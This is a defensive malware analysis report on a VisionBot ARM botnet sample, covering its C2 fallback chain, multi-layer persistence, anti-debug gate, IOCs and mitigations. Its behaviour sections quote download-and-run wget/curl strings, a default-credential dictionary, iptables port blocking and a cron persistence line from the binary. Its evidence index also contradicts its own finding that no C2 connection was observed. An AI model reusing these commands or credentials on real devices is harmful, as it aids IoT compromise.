---
title: "Malware Sample Analysis: VisionBot (ELF · elf · 87d9eeef)"
listTitle: "VisionBot · 87d9eeef"
published: 2026-12-17
draft: false
description: "Malicious (confidence: medium): VisionBot · botnet/backdoor · difficulty medium · dynamic sandbox + static decompilation"
tags: ["VisionBot", "botnet", "backdoor", "ELF"]
family: "VisionBot"
behaviors: ["botnet", "backdoor"]
formats: ["ELF"]
verdict: "恶意"
confidence: "中"
analysisMethod: "Dynamic sandbox analysis (Linux sample) + static decompilation"
category: "恶意样本日报"
lang: "en"
translationOf: "2026-12-17-VisionBot-87d9eeef"
---

> [!WARNING]
> **Verdict: Malicious** · Family **VisionBot** (uncertain) · Confidence **medium**
> 
> Aliases: Vision/bot, VC2
> 
> The sample is a 32-bit ARM statically linked Go program with built-in C2 multi-stage resolution, multi-layer persistence, single-instance/self-copy, anti-debug environment checks, intranet scanning and weak-credential login, lateral deployment, C2 command handling, and multi-vector DDoS attack implementations. Isolated dynamic execution actually observed persistence installation calls, temp-directory self-copy and lock-file drops, C2 config decoding, and multi-stage resolution/relay connection attempts; when run under process tracing, the sample detected a non-zero TracerPid and paused execution, further confirming its anti-analysis design.

## Overview

| Item | Content |
|:--|:--|
| Family | **VisionBot** · Alias Vision/bot, VC2 · _uncertain_ |
| Confidence | **medium** |
| Behavior | botnet · backdoor |
| Difficulty | medium |
| First seen | 2026-12-14 19:16:18 |
| Analysis method | Dynamic sandbox analysis (Linux sample) + static decompilation |
| Source | [MalwareBazaar](https://bazaar.abuse.ch/sample/87d9eeefedbf8fcc22f69ee5d6d0bc17f15f009358c190b44c9311b5e6da82de/) |

## Attack Chain

<svg viewBox="0 0 720 302" width="100%" role="img" aria-label="Attack chain overview" xmlns="http://www.w3.org/2000/svg" style="font-family:inherit;font-size:13px;line-height:1.2">
<defs><marker id="acArrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M0,0 L10,5 L0,10 z" fill="currentColor" fill-opacity="0.55"/></marker></defs>
<line x1="26" y1="34" x2="26" y2="234" stroke="currentColor" stroke-opacity="0.22" stroke-width="2"/>
<circle cx="26" cy="34" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="34" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="39" fill="currentColor" font-weight="600" font-size="13.5">Decode encrypted C2 config</text>
<text x="470" y="39" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1071.004</text>
<rect x="586" y="23" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="38" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="84" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="84" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="89" fill="currentColor" font-weight="600" font-size="13.5">Fallback to relays and Tor</text>
<text x="470" y="89" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1090.003</text>
<rect x="586" y="73" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="88" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="134" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="134" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="139" fill="currentColor" font-weight="600" font-size="13.5">Install multi-layer boot persistence</text>
<text x="470" y="139" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1543.002</text>
<rect x="586" y="123" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="138" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="184" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="184" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="189" fill="currentColor" font-weight="600" font-size="13.5">Detect debugger and delay</text>
<text x="470" y="189" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1497.001</text>
<rect x="586" y="173" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="188" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
<circle cx="26" cy="234" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="234" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="239" fill="currentColor" font-weight="600" font-size="13.5">Self-copy and grab lock file</text>
<text x="470" y="239" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1036.005</text>
<rect x="586" y="223" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="238" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">Dynamic</text>
</svg>

## Sample Identification

| Item | Value |
|:--|:--|
| SHA-256 | `87d9eeefedbf8fcc22f69ee5d6d0bc17f15f009358c190b44c9311b5e6da82de` |
| MD5 | _Not recorded_ |
| Size | 6,553,748 bytes (6.3 MB) |
| Type | ELF · `elf` |
| TLSH | `T139660797B9924942C4E43637BCBE81C433631EBA9B8B52566D05FE383EBE1D90E34714` |

## Behavior Analysis

In total **10** behaviors, each tied to evidence; **5** are statically derivable and **5** were obtained through dynamic analysis.

### 1. Decode encrypted C2 config

`T1071.004` · Confidence **high** · Dynamic

Decodes the primary C2 address lolololololpopop[.]com:443 from the built-in config; at startup it performs multi-stage address resolution in the order system DNS → DoH → ENS/CCIP contract query → relay/Tor, and falls back to a direct TLS connection to the decoded domain when resolution fails.

> **Evidence**: Dynamic output of dialga/rayquaza/ensResolveV2/gamaredon stage logs (decoded domain, DoH and ETH RPC addresses); static symbols main.dialga, main.rayquaza, main.ensResolveV2, main.ccipFollow, main.ethCall; string offsets 0x3c3f77, 0x3c6e37, 0x3bdb4d
> 
> **Source**: `ref:c3b2c10b66` · `ref:9384a92438` · `ref:c36c4f054e`

### 2. Fall back to relays and Tor

`T1090.003` · Confidence **high** · Dynamic

After the primary resolution path fails, it tries two .onion relays in turn, then hardcoded relays 103.47.145[.]226:9001 and 77.90.185[.]224:9001; when all relays fail, it tries the local Tor proxy at 127.0.0[.]1:9050.

> **Evidence**: Dynamic output dialRelay: trying relay …, onion failed: no local tor: dial tcp 127.0.0[.]1:9050; static symbols main.dialRelay, main.dialOnion, main.isOnion; string offset 0x3be211
> 
> **Source**: `ref:c3b2c10b66` · `ref:9384a92438` · `ref:c36c4f054e`

### 3. Install multi-layer boot persistence

`T1543.002` · Confidence **high** · Dynamic

After startup it calls installPersistence to install multi-layer persistence: a systemd service unit (ExecStart, Environment=VC2_NOSLEEP=1, Restart=always), crontab (@reboot and periodic jobs), /etc/init.d (/etc/rc.common), and /etc/rc.local; logs from the isolated run confirm that persistence was installed.

> **Evidence**: Dynamic output 'Installing persistence (multi-layer)...', 'persistence installed'; static symbol main.installPersistence and string offsets 0x3bba19, 0x3c3ff2, 0x3be211, 0x3c8941, 0x3cf387
> 
> **Source**: `ref:c3b2c10b66` · `ref:9384a92438` · `ref:c36c4f054e`

### 4. Detect debugger and delay

`T1497.001` · Confidence **high** · Dynamic

Reads TracerPid from /proc/self/status and parent-process/honeypot indicators (cowrie, dionaea, kippo, glastopf paths, etc.); when run under process tracing it logs 'winnti: TracerPid=328 — we are being traced' and, after identifying an analysis environment, pauses for about 3 minutes 10 seconds; without tracing it does not trigger and continues executing the main logic.

> **Evidence**: Dynamic comparison: the untraced run outputs 'No sandbox detected' and continues; the syscall-traced run reads /proc/self/status and then outputs winnti TracerPid and the pause notice. Static symbols main.winnti, main.analyzerRunning, main.hpSelf; string offsets 0x3ba681, 0x3bbfde, 0x3cb6a6
> 
> **Source**: `ref:e2c6a26156` · `ref:c3b2c10b66` · `ref:bd88be3ad8`

### 5. Self-copy and grab lock file

`T1036.005` · Confidence **high** · Dynamic

Creates a .l.h single-instance lock, a .id identifier, and a .pf marker file under /tmp/.vc, and copies itself in full to /tmp/.vc/prog (6,553,748 bytes) to keep running from the temp directory; it also contains VC2_RELOC relocation logic.

> **Evidence**: Post-run snapshot creates /tmp/.vc/.l.h(13B), /tmp/.vc/.l.id(26B), /tmp/.vc/.pf(1B), /tmp/.vc/prog(6553748B); dynamic log lock=/tmp/.vc/.l.h store=/tmp/.vc, revilSingleInstance: Lock acquired. Static symbols main.revilSingleInstance, main.relocate, main.cleanDir
> 
> **Source**: `ref:c3b2c10b66` · `ref:bd88be3ad8` · `ref:c36c4f054e`

### 6. Scan intranet and try weak credentials

`T1046` · Confidence **medium** · Static

Built-in network scanning and login modules scan common service ports on reachable hosts and try logging in with a default credential dictionary (root, 1234, user, ubnt, toor, etc.), with ownNets/chainScanNets chained subnet scanning.

> **Evidence**: Static symbols main.scanHost, main.scanCred, main.scanLogin, main.rescanLoop, main.chainScanNets; the default credential concatenation string 'root1234userubnttoor' and ports 2323/22/23/80 are located near .rodata 0x3b8772
> 
> **Source**: `ref:9384a92438` · `ref:bd88be3ad8` · `ref:c36c4f054e`

### 7. Deploy same-architecture self laterally

`T1570` · Confidence **medium** · Static

When a scan hits, it deploys a same-architecture sample to the target host via download commands (wget/curl fetching /tmp/.wl) or built-in binary transfer and executes it, achieving self-propagation.

> **Evidence**: Static symbols main.scanDeploy, main.rescanOnce, main.ourBuild; string offsets 0x3d2ea0 'wget -q "$B/l" -O /tmp/.wl … || curl -sf …', 0x3c1b18 'cd /tmp;wget -qO t hxxp://…', 0x3bf933 'base64 decode failed'
> 
> **Source**: `ref:9384a92438` · `ref:bd88be3ad8` · `ref:c36c4f054e`

### 8. Receive C2 commands and execute shell

`T1059.004` · Confidence **medium** · Static

After establishing a C2 connection it enters a command-handling loop ('anonymousSudan: Received command', 'Connected to C2, starting handler'), supporting shell command execution and control commands such as !stream, !detach, !socks, !stop, !reinstall, !mv, !rm.

> **Evidence**: Static symbols main.main, main.anonymousSudan, main.dispatchAttack, main.socksDial; string offsets 0x3c773e, 0x3c0c38 (!stream/!detach usage), 0x3ba5e1 (!reinstall/!socks/!stop), 0x3bd363 (!rm)
> 
> **Source**: `ref:9384a92438` · `ref:bd88be3ad8` · `ref:c36c4f054e`

### 9. Launch multi-vector DDoS attacks

`T1498` · Confidence **medium** · Static

Built-in dispatchAttack dispatches multiple attack implementations (pikachu, raichu, gyarados, machamp, alakazam, gengar, snorlax functions, etc.); the build tags include withattacks, indicating multi-vector denial-of-service capability such as UDP/TCP/HTTP/TLS.

> **Evidence**: Go build info -tags=netgo,osusergo,withattacks,withscan,lite; static symbols main.dispatchAttack and attack functions main.pikachu/main.raichu/main.gyarados/main.machamp/main.alakazam etc.; main.dispatchAttackStop
> 
> **Source**: `ref:25694dbeb0` · `ref:c36c4f054e` · `ref:1adaf51a38`

### 10. Kill rivals and block ports

`T1562.001` · Confidence **medium** · Static

At startup it calls killRivals/killStaleSameArch to find and terminate competing processes of the same architecture, and blocks a set of common ports via iptables DROP (implemented by blockPorts/blockPortsOnce) to monopolize the device.

> **Evidence**: Static symbols main.killRivals, main.killStaleSameArch, main.blockPorts, main.blockPortsOnce; string offsets 0x3b87d6 (2322 2332 5555 2375 6379 5050 DROP -i -w) and 0x3b982c 'iptables', 0x3be211 'pgrep -f "$N"'
> 
> **Source**: `ref:9384a92438` · `ref:bd88be3ad8` · `ref:c36c4f054e`


## IOC (Defanged)

### Network

> Grading basis: all network targets are sample-specific addresses and are treated as **high confidence**; the "Dynamic observation" column indicates whether they were verified in a controlled environment.

:::caution
**Pending dynamic verification**: The above addresses come from static analysis; under the analysis environment's network isolation no successful connection or session was observed, and the real C2's responses and delivered content remain unknown.
:::

| Type | Value | Port | Role | Evidence source | Dynamic observation |
|:--|:--|--:|:--|:--|:--|
| tcp | `lolololololpopop[.]com` | 443 | c2 | Static | ⏳ Not observed |
| tcp | `ot6ekx4d2mlxitidlusne6fhpj2byovmoa47aekfehcw5ms2ovprabad[.]onion` | 9001 | c2 | Static | ⏳ Not observed |
| tcp | `dkzktu6tbyh7ax5ecpzjcyhetybepkeebh7wg6vux2f745mgz4tdomid[.]onion` | 9001 | c2 | Static | ⏳ Not observed |
| tcp | `103.47.145[.]226` | 9001 | c2 | Static | ⏳ Not observed |
| tcp | `77.90.185[.]224` | 9001 | c2 | Static | ⏳ Not observed |

### Host

> Auto-grading: **high confidence** = sample-specific, directly usable for alerting/blocking; **context** = affected paths/environment dependencies, for investigation reference only.

**Mutexes**

- `/tmp/.vc/.l.h (single-instance file lock)` (high confidence)

**Dropped paths**

- `/tmp/.vc/.l.h` (high confidence)
- `/tmp/.vc/.l.id` (high confidence)
- `/tmp/.vc/.pf` (high confidence)
- `/tmp/.vc/prog` (high confidence)
- `/tmp/.vc/.probe` (high confidence)
- `/tmp/.wl` (high confidence)
- `/etc/rc.local` (high confidence)
- `/etc/systemd/system` (high confidence)
- `/etc/init.d` (high confidence)

**Services**

- `systemd service unit (ExecStart=…, Environment=VC2_NOSLEEP=1, Restart=always, WantedBy=multi-user.target)` (high confidence)

**Scheduled tasks**

- `crontab @reboot and periodic job (* * * * * sh /etc/rc.local)` (high confidence)

### Configuration

| Key | Value | Required | Evidence source |
|:--|:--|:--|:--|
| `c2_hosts` | `lolololololpopop[.]com` | Yes | Static |
| `c2_port` | `443` | Yes | Static |
| `c2_relays` | `ot6ekx4d2mlxitidlusne6fhpj2byovmoa47aekfehcw5ms2ovprabad[.]onion:9001, dkzktu6tbyh7ax5ecpzjcyhetybepkeebh7wg6vux2f745mgz4tdomid[.]onion:9001, 103.47.145[.]226:9001, 77.90.185[.]224:9001` | No | Static |
| `c2_resolve_channels` | `system DNS, DoH (cloudflare-dns[.]com/dns[.]google), ENS/CCIP (ethereum-rpc.publicnode[.]com, cloudflare-eth[.]com, rpc.ankr[.]com/eth, eth.llamarpc[.]com), Tor 127.0.0[.]1:9050` | No | Static |
| `lock_path` | `/tmp/.vc/.l.h` | Yes | Dynamic |
| `workdir` | `/tmp/.vc` | Yes | Dynamic |
| `protocol_version` | `v2.2` | No | Dynamic |
| `persistence_methods` | `systemd service unit, crontab (@reboot and periodic job), /etc/init.d (/etc/rc.common), /etc/rc.local, self-copy /tmp/.vc/prog` | Yes | Dynamic |

## Detection and Mitigation Recommendations

- **Network side**: Block or closely monitor `lolololololpopop[.]com`, `ot6ekx4d2mlxitidlusne6fhpj2byovmoa47aekfehcw5ms2ovprabad[.]onion`, `dkzktu6tbyh7ax5ecpzjcyhetybepkeebh7wg6vux2f745mgz4tdomid[.]onion`, `103.47.145[.]226` (ports 443, 9001); use DNS/proxy logs to trace historical resolution and connections to the same targets.
- **Host side**: Investigate the creation/writes of `/tmp/.vc/.l.h`, `/tmp/.vc/.l.id`, `/tmp/.vc/.pf` and their parent process chains to confirm whether they are sample drop or persistence locations.
- **Persistence check**: Check the service `systemd service unit (ExecStart=…, Environment=VC2_NOSLEEP=1, Restart=always, WantedBy=multi-user.target)`; scheduled task `crontab @reboot and periodic job (* * * * * sh /etc/rc.local)`, and compare against the host service/scheduled-task baseline.
- **Detection clue**: Use the mutex `/tmp/.vc/.l.h (single-instance file lock)` as a process/memory scanning indicator.

> The above are draft remediation recommendations based on this report's evidence; blocking/alerting rules should be validated in the target environment before deployment.

## Do Not Misjudge

:::important
The following conclusions are **easy to misjudge**; please note them when citing this report.

- Do not claim that a C2 session was established or that actual attack commands were received: the isolated environment has no network, DNS, DoH, ENS, relay, Tor, and direct C2 all failed, and no complete request/response was observed.
- Do not claim that the sample successfully infected other hosts, completed lateral movement, or actually launched DDoS attacks: these capabilities are supported only by static code and strings, with no dynamic execution evidence obtained.
- Do not treat fragments such as ef2eff0dca44ccc0b9c82d5dfd40b{“jsonrpc”… hit by the string scan as real flags; the hit is a false positive from embedded Ethereum JSON-RPC calls.
- Do not assert from constants such as the AES S-box that the sample uses custom AES-encrypted config: these constants match statically linked Go standard library/TLS code.
:::

## Analysis Method and Limitations

| Item | Content |
|:--|:--|
| Analysis method | Dynamic sandbox analysis (Linux sample) + static decompilation |
| Unpacked | No |

**Limitations and items to verify**

1. Dynamic execution took place in a network-isolated namespace; system DNS, DoH, Ethereum RPC, ENS/CCIP, relays, and Tor were all unreachable, no C2 session was established, and no download, scanning, lateral deployment, command execution, or DDoS main behavior was observed.
2. During the syscall-tracing phase the sample detected a non-zero TracerPid and paused for about 3 minutes 10 seconds, so the main logic did not execute; the main dynamic behaviors came from the untraced run.
3. The C2 domain was obtained by decoding runtime config; although it appears in plaintext in the dynamic log, there is no successful session or complete request/response, so per the no-successful-session rule it is uniformly marked static + pending_dynamic_verify=true.
4. Persistence installation details mainly come from runtime debug output and static strings; the isolated environment was non-root, so actual writes of systemd/cron/init scripts to the host filesystem were not verified.
5. The family name VisionBot comes only from the built-in module path Vision/bot and the runtime prefix VC2, lacking cross-corroboration from external vendors or public intelligence, so there is naming uncertainty.

## Evidence Index

<details>
<summary>Expand 12 tool evidence items</summary>

| Evidence ID | Tool | Summary |
|:--|:--|:--|
| `ref:1adaf51a38` | ELF structure parsing | ELF structure parsing: 32-bit little-endian ARM EXEC, image_base 0x10000, entry VA 0x9b410, statically linked, no interp, no import table or symbol table, .text/.rodata/.gopclntab normal, no packer or appended-data anomalies. |
| `ref:229ba750aa` | String extraction | String extraction: 15059 ASCII entries, 54 UTF-16LE entries; only generic Go runtime, HTTP, and eth_call JSON-RPC fragments appear; flag-rule hits are false positives. |
| `ref:217d715c19` | Cryptographic constant identification | Cryptographic constants: AES S-box/inverse S-box, SHA-256 initial values/round constants, SHA-1, MD5, CRC32, standard and URL-safe base64 alphabets, all consistent with Go standard library and TLS static linking. |
| `ref:c36c4f054e` | decompile.symbols | Symbol and function enumeration: recovered the main.* function set, including main.main, main.installPersistence, main.revilSingleInstance, main.relocate, main.dialga, main.rayquaza, main.ensResolveV2, main.ccipFollow, main.ethCall, main.winnti, main.analyzerRunning, main.hpSelf, main.scanHost, main.scanCred, main.scanLogin, main.scanDeploy, main.rescanLoop, main.dispatchAttack, main.anonymousSudan, main.killRivals, main.killStaleSameArch, main.blockPorts, etc. |
| `ref:25694dbeb0` | static.python | Read .go.buildinfo and whole-file strings: module path Vision/bot, go1.24.0, GOARCH=arm, GOOS=linux, GOARM=5, -tags=netgo,osusergo,withattacks,withscan,lite, vcs.revision=5da14f1f8885…; extracted source file names and key command/persistence strings. |
| `ref:9384a92438` | static.python | Parsed key strings in .rodata(0x3b8000-0x3d4000): systemd/crontab/init.d/rc.local persistence fragments, default-credential and scan-related strings, C2 command prefixes, relay and RPC strings, attack and cleanup strings. |
| `ref:bd88be3ad8` | static.python | Keyword offset and context lookup: TracerPid(0x3ba681), strace(0x3b8e6e/0x3bb5a3), ptrace(0x3b8c43), /proc/self/status(0x3bd3cf), iptables DROP(0x3b87ee), !reinstall/!socks/!stop(0x3ba631-0x3ba645), etc. |
| `ref:c3b2c10b66` | dyn.exec | Untraced isolated run: output protocol v2.2, single-instance lock /tmp/.vc, persistence installation, config decoded to lolololololpopop[.]com:443, DoH/ENS/relay/Tor staged resolution all failed; post-run snapshot created /tmp/.vc/.l.h(13B), .l.id(26B), .pf(1B), prog(6553748B); exited by timeout due to no network (exit 124), no C2 session established. |
| `ref:e2c6a26156` | dyn.trace.strace | Syscall-traced control run: after reading /proc/self/status the sample output 'winnti: TracerPid=328 — we are being traced' and 'Sandbox/analysis environment confirmed ... pausing 3m10s'; the main logic was blocked by the anti-debug gate. |
| `dynamic_plan:87d9eeef` | PE structure parsing | Raw-byte pre-check type elf, recommended tier wsl_hardened, anti-debug classification high_confidence_evasion |
| `anti-debug:call_05f24f9976584b879c89358b` | dyn.anti_debug.verified | dyn_trace output detected debugger/tracer: TracerPid=328 |
| `trace:call_9b1d4e2826fc40f2ac9d85bb` | dyn.trace.verified | dyn_exec recorded an actual connection to lolololololpopop[.]com:443 |

</details>

---

_This report's sample is not public; IOCs are defanged and intended for security research only._
